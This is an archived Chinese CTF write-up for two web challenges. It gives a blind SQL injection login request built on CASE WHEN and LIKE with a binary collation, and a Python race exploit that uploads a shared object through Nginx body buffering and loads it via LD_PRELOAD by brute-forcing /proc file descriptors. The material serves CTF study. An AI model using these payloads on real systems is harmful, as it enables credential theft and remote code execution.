---
title: SUSCTF→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/E7pagSEjO
published_at: '2022-03-19'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
summary: 2022虎符
license: 版权归原作者所有
content_hash: sha256:43af145460ac2692ee8c3e98aec3eb0ec9753f15c876f6ad2d899d5d51ae7b78
---

> **原文标题**：SUSCTF→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/E7pagSEjO>
> **发布日期**：2022-03-19 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

sql注入

```
POST /login HTTP/1.1
Host: 127.0.0.1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:47.0) Gecko/20100101 Firefox/47.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 126

username='||case'1'when`password`like'm52FPlDxYyLB_eIzAr_8gxh$'COLLATE`utf8mb4_bin`then'1'else~1%2B~1%2B'1'end='0&password=123
```

case when 代替if
else就取反溢出。报错。会500
翻文档`https://dev.mysql.com/doc/refman/8.0/en/string-comparison-functions.html`
大小写。然后like匹配就完事了

# ezphp

hxp的缓存文件配合LD_PRELOAD

```
https://lewin.co.il/winning-the-impossible-race-an-unintended-solution-for-includers-revenge-counter-hxp-2021/
```

脚本改改就行

上传一个so。后面藏字符不影响。
然后爆破pid和fd。跑就完事了。

````
import requests
import threading
import multiprocessing
import threading
import random

SERVER = "http://127.0.0.1/"
# Set the following to True to use the above set of PIDs instead of scanning:
USE_NGINX_PIDS_CACHE = True

def create_requests_session():
    session = requests.Session()
    # Create a large HTTP connection pool to make HTTP requests as fast as possible without TCP handshake overhead
    adapter = requests.adapters.HTTPAdapter(pool_connections=1000, pool_maxsize=10000)
    session.mount('http://', adapter)
    return session

def send_payload(requests_session, body_size=1024000):
    try:
        # The file path (/bla) doesn't need to exist - we simply need to upload a large body to Nginx and fail fast
        payload = open("payload.so","rb").read()
        requests_session.post(SERVER + "/index.php", data=(payload + (b"a" * (body_size - len(payload)))))
    except:
        pass

def send_payload_worker(requests_session):
    while True:
        send_payload(requests_session)

def send_payload_multiprocess(requests_session):
    # Use all CPUs to send the payload as request body for Nginx
    for _ in range(multiprocessing.cpu_count()):
        p = multiprocessing.Process(target=send_payload_worker, args=(requests_session,))
        p.start()

def generate_random_path_prefix(nginx_pids):
    # This method creates a path from random amount of ProcFS path components. A generated path will look like /proc/<nginx pid 1>/cwd/proc/<nginx pid 2>/root/proc/<nginx pid 3>/root
    path = ""
    component_num = random.randint(0, 10)
    for _ in range(component_num):
        pid = random.choice(nginx_pids)
        if random.randint(0, 1) == 0:
            path += f"/proc/{pid}/cwd"
        else:
            path += f"/proc/{pid}/root"
    return path

def read_file(requests_session, nginx_pid, fd, nginx_pids):
    nginx_pid_list = list(nginx_pids)
    while True:
        path = generate_random_path_prefix(nginx_pid_list)
        path += f"/proc/{nginx_pid}/fd/{fd}"
        try:
            d = requests_session.get(SERVER + f"/index.php?env=LD_PRELOAD%3D{path}").text
        except:
            continue
        # Flags are formatted as hxp{<flag>}
        if "hxp" in d:
            print("Found flag! ")
            print(d)

def read_file_worker(requests_session, nginx_pid, nginx_pids):
    # Scan Nginx FDs between 10 - 45 in a loop. Since files and sockets keep closing - it's very common for the request body FD to open within this range
    for fd in range(10, 45):
        thread = threading.Thread(target = read_file, args = (requests_session, nginx_pid, fd, nginx_pids))
        thread.start()

def read_file_multiprocess(requests_session, nginx_pids):
    for nginx_pid in nginx_pids:
        p = multiprocessing.Process(target=read_file_worker, args=(requests_session, nginx_pid, nginx_pids))
        p.start()

if __name__ == "__main__":
    requests_session = create_requests_session()
    send_payload_multiprocess(requests_session)
    nginx_pids = set([1,2,3,4,5,6,7,8,9,10,11,12,13,14,15])
    read_file_multiprocess(requests_session, nginx_pids)
    ```
````

下一篇：
[SUSCTF→](https://guokeya.github.io/post/M-7Ryd0zU/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
